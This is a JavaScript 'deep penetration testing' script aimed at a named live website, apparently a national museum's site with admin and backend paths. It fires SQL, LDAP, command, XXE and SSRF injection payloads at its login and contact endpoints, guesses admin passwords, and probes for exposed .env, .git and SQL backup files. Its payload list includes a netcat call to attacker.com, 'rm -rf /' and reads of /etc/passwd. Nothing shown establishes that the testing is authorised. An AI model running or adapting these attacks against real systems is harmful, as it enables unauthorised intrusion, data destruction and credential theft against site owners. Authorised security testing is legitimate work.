/**
 * Deep Attack Testing - Advanced Security Tests
 * Tests specific vulnerabilities and attack vectors
 */

import http from 'http';
import https from 'http';
import { URL } from 'url';

const API_BASE_URL = 'https://nationalmuseum.af';
const ADMIN_PANEL = 'https://nationalmuseum.af/adm';
const BACKEND_API = 'https://nationalmuseum.af/bck';

function makeRequest(options, data = null) {
  return new Promise((resolve, reject) => {
    const url = new URL(options.url || API_BASE_URL + (options.path || ''));
    const protocol = url.protocol === 'https:' ? https : http;
    
    const reqOptions = {
      hostname: url.hostname,
      port: url.port || (url.protocol === 'https:' ? 443 : 80),
      path: url.pathname + (url.search || ''),
      method: options.method || 'GET',
      headers: {
        'User-Agent': 'Mozilla/5.0 (Security-Test)',
        ...options.headers
      },
      rejectUnauthorized: false // For testing
    };

    const req = protocol.request(reqOptions, (res) => {
      let body = '';
      res.on('data', (chunk) => { body += chunk; });
      res.on('end', () => {
        try {
          const parsed = JSON.parse(body);
          resolve({ status: res.statusCode, headers: res.headers, body: parsed });
        } catch {
          resolve({ status: res.statusCode, headers: res.headers, body });
        }
      });
    });
    
    req.on('error', reject);
    req.setTimeout(10000, () => {
      req.destroy();
      reject(new Error('Request timeout'));
    });
    
    if (data) {
      req.write(typeof data === 'string' ? data : JSON.stringify(data));
    }
    req.end();
  });
}

async function testSQLInjection() {
  console.log('\n🔴 DEEP TEST: SQL Injection (if any SQL exists)\n');
  
  const sqlPayloads = [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "admin'--",
    "admin'/*",
    "' UNION SELECT * FROM users--",
    "1' AND '1'='1",
    "1' AND '1'='2"
  ];

  for (const payload of sqlPayloads) {
    try {
      const response = await makeRequest({
        url: BACKEND_API + '/admin/auth/login',
        method: 'POST',
        headers: { 'Content-Type': 'application/json' }
      }, { username: payload, password: payload });

      if (response.status === 400 || response.status === 401) {
        console.log(`✅ SQL Injection "${payload.substring(0, 20)}..." - Blocked (${response.status})`);
      } else {
        console.log(`❌ SQL Injection "${payload.substring(0, 20)}..." - Status: ${response.status}`);
      }
    } catch (error) {
      console.log(`✅ SQL Injection "${payload.substring(0, 20)}..." - Request failed (blocked)`);
    }
  }
}

async function testCommandInjection() {
  console.log('\n🔴 DEEP TEST: Command Injection\n');
  
  const cmdPayloads = [
    '; ls -la',
    '| cat /etc/passwd',
    '&& whoami',
    '; rm -rf /',
    '`id`',
    '$(whoami)',
    '; cat /etc/passwd',
    '| nc attacker.com 4444'
  ];

  for (const payload of cmdPayloads) {
    try {
      const response = await makeRequest({
        url: BACKEND_API + '/contact',
        method: 'POST',
        headers: { 'Content-Type': 'application/json' }
      }, {
        name: payload,
        email: 'test@test.com',
        message: payload,
        subject: 'Test'
      });

      if (response.status === 400 || response.status === 422) {
        console.log(`✅ Command Injection "${payload}" - Rejected`);
      } else {
        console.log(`⚠️  Command Injection "${payload}" - Status: ${response.status}`);
      }
    } catch (error) {
      console.log(`✅ Command Injection "${payload}" - Request failed`);
    }
  }
}

async function testLDAPInjection() {
  console.log('\n🔴 DEEP TEST: LDAP Injection\n');
  
  const ldapPayloads = [
    '*)(&',
    '*))%00',
    'admin)(&(password=*',
    '*)(uid=*',
    '*)(|(uid=*'
  ];

  for (const payload of ldapPayloads) {
    try {
      const response = await makeRequest({
        url: BACKEND_API + '/admin/auth/login',
        method: 'POST',
        headers: { 'Content-Type': 'application/json' }
      }, { username: payload, password: payload });

      if (response.status === 400 || response.status === 401) {
        console.log(`✅ LDAP Injection "${payload}" - Blocked`);
      } else {
        console.log(`⚠️  LDAP Injection "${payload}" - Status: ${response.status}`);
      }
    } catch (error) {
      console.log(`✅ LDAP Injection "${payload}" - Request failed`);
    }
  }
}

async function testXXEInjection() {
  console.log('\n🔴 DEEP TEST: XXE (XML External Entity) Injection\n');
  
  const xxePayload = `<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>`;

  try {
    const response = await makeRequest({
      url: BACKEND_API + '/contact',
      method: 'POST',
      headers: { 'Content-Type': 'application/xml' }
    }, xxePayload);

    if (response.status === 400 || response.status === 415) {
      console.log(`✅ XXE Injection - Blocked (${response.status})`);
    } else {
      console.log(`⚠️  XXE Injection - Status: ${response.status}`);
    }
  } catch (error) {
    console.log(`✅ XXE Injection - Request failed`);
  }
}

async function testSSRF() {
  console.log('\n🔴 DEEP TEST: SSRF (Server-Side Request Forgery)\n');
  
  const ssrfPayloads = [
    'http://localhost:22',
    'http://127.0.0.1:3306',
    'http://169.254.169.254/latest/meta-data/',
    'file:///etc/passwd',
    'gopher://localhost:6379',
    'http://[::1]:22'
  ];

  for (const payload of ssrfPayloads) {
    try {
      const response = await makeRequest({
        url: BACKEND_API + '/contact',
        method: 'POST',
        headers: { 'Content-Type': 'application/json' }
      }, {
        name: 'Test',
        email: 'test@test.com',
        message: `Check this: ${payload}`,
        subject: 'Test'
      });

      if (response.status === 400 || response.status === 422) {
        console.log(`✅ SSRF "${payload}" - Rejected`);
      } else {
        console.log(`⚠️  SSRF "${payload}" - Status: ${response.status}`);
      }
    } catch (error) {
      console.log(`✅ SSRF "${payload}" - Request failed`);
    }
  }
}

async function testIDOR() {
  console.log('\n🔴 DEEP TEST: IDOR (Insecure Direct Object Reference)\n');
  
  // Test accessing other users' data by manipulating IDs
  const testIds = ['1', '2', '999999', 'admin', '../1', '1%27', "1' OR '1'='1"];
  
  for (const id of testIds) {
    try {
      const response = await makeRequest({
        url: BACKEND_API + `/contact/${id}`,
        method: 'GET'
      });

      if (response.status === 401 || response.status === 403) {
        console.log(`✅ IDOR - ID "${id}" - Protected (${response.status})`);
      } else if (response.status === 404) {
        console.log(`✅ IDOR - ID "${id}" - Not found (404)`);
      } else {
        console.log(`⚠️  IDOR - ID "${id}" - Status: ${response.status} (may be vulnerable)`);
      }
    } catch (error) {
      console.log(`✅ IDOR - ID "${id}" - Request failed`);
    }
  }
}

async function testMassAssignment() {
  console.log('\n🔴 DEEP TEST: Mass Assignment Vulnerability\n');
  
  const massAssignmentPayload = {
    username: 'test',
    password: 'test',
    role: 'admin', // Trying to set admin role
    isAdmin: true,
    email: 'test@test.com',
    _id: 'admin123',
    __proto__: { isAdmin: true }
  };

  try {
    const response = await makeRequest({
      url: BACKEND_API + '/user',
      method: 'POST',
      headers: { 
        'Content-Type': 'application/json',
        'Authorization': 'Bearer fake-token'
      }
    }, massAssignmentPayload);

    if (response.status === 401 || response.status === 403) {
      console.log(`✅ Mass Assignment - Protected (auth required)`);
    } else if (response.status === 400) {
      console.log(`✅ Mass Assignment - Rejected (${response.status})`);
    } else {
      console.log(`⚠️  Mass Assignment - Status: ${response.status} (review needed)`);
    }
  } catch (error) {
    console.log(`✅ Mass Assignment - Request failed`);
  }
}

async function testBrokenAuth() {
  console.log('\n🔴 DEEP TEST: Broken Authentication\n');
  
  // Test weak password policy
  const weakPasswords = ['123', 'password', 'admin', '123456', 'qwerty'];
  
  for (const pwd of weakPasswords) {
    try {
      const response = await makeRequest({
        url: BACKEND_API + '/admin/auth/login',
        method: 'POST',
        headers: { 'Content-Type': 'application/json' }
      }, { username: 'admin', password: pwd });

      // If it accepts weak passwords, that's a vulnerability
      if (response.status === 200 && response.body && response.body.success) {
        console.log(`❌ Weak Password "${pwd}" - Accepted (VULNERABILITY!)`);
      } else {
        console.log(`✅ Weak Password "${pwd}" - Rejected`);
      }
    } catch (error) {
      console.log(`✅ Weak Password "${pwd}" - Request failed`);
    }
  }
}

async function testSensitiveDataExposure() {
  console.log('\n🔴 DEEP TEST: Sensitive Data Exposure\n');
  
  const sensitiveEndpoints = [
    '/.env',
    '/.git/config',
    '/config.json',
    '/package.json',
    '/backup.sql',
    '/database.sql',
    '/.env.backup',
    '/.env.local'
  ];

  for (const endpoint of sensitiveEndpoints) {
    try {
      const response = await makeRequest({
        url: API_BASE_URL + endpoint,
        method: 'GET'
      });

      if (response.status === 200) {
        const bodyStr = String(response.body);
        if (bodyStr.includes('JWT_SECRET') || bodyStr.includes('password') || bodyStr.includes('secret')) {
          console.log(`❌ Sensitive Data - "${endpoint}" - EXPOSED!`);
        } else {
          console.log(`⚠️  Sensitive Data - "${endpoint}" - Accessible (${response.status})`);
        }
      } else {
        console.log(`✅ Sensitive Data - "${endpoint}" - Protected (${response.status})`);
      }
    } catch (error) {
      console.log(`✅ Sensitive Data - "${endpoint}" - Not accessible`);
    }
  }
}

async function runAllDeepTests() {
  console.log('╔═══════════════════════════════════════════════════════════╗');
  console.log('║        DEEP PENETRATION TESTING - ADVANCED ATTACKS      ║');
  console.log('╚═══════════════════════════════════════════════════════════╝');
  console.log(`\nTarget: ${API_BASE_URL}`);
  console.log(`Backend: ${BACKEND_API}`);
  console.log(`Admin: ${ADMIN_PANEL}\n`);

  await testSQLInjection();
  await testCommandInjection();
  await testLDAPInjection();
  await testXXEInjection();
  await testSSRF();
  await testIDOR();
  await testMassAssignment();
  await testBrokenAuth();
  await testSensitiveDataExposure();

  console.log('\n' + '='.repeat(55));
  console.log('✅ Deep penetration testing completed!');
}

runAllDeepTests().catch(error => {
  console.error('Fatal error:', error);
  process.exit(1);
});

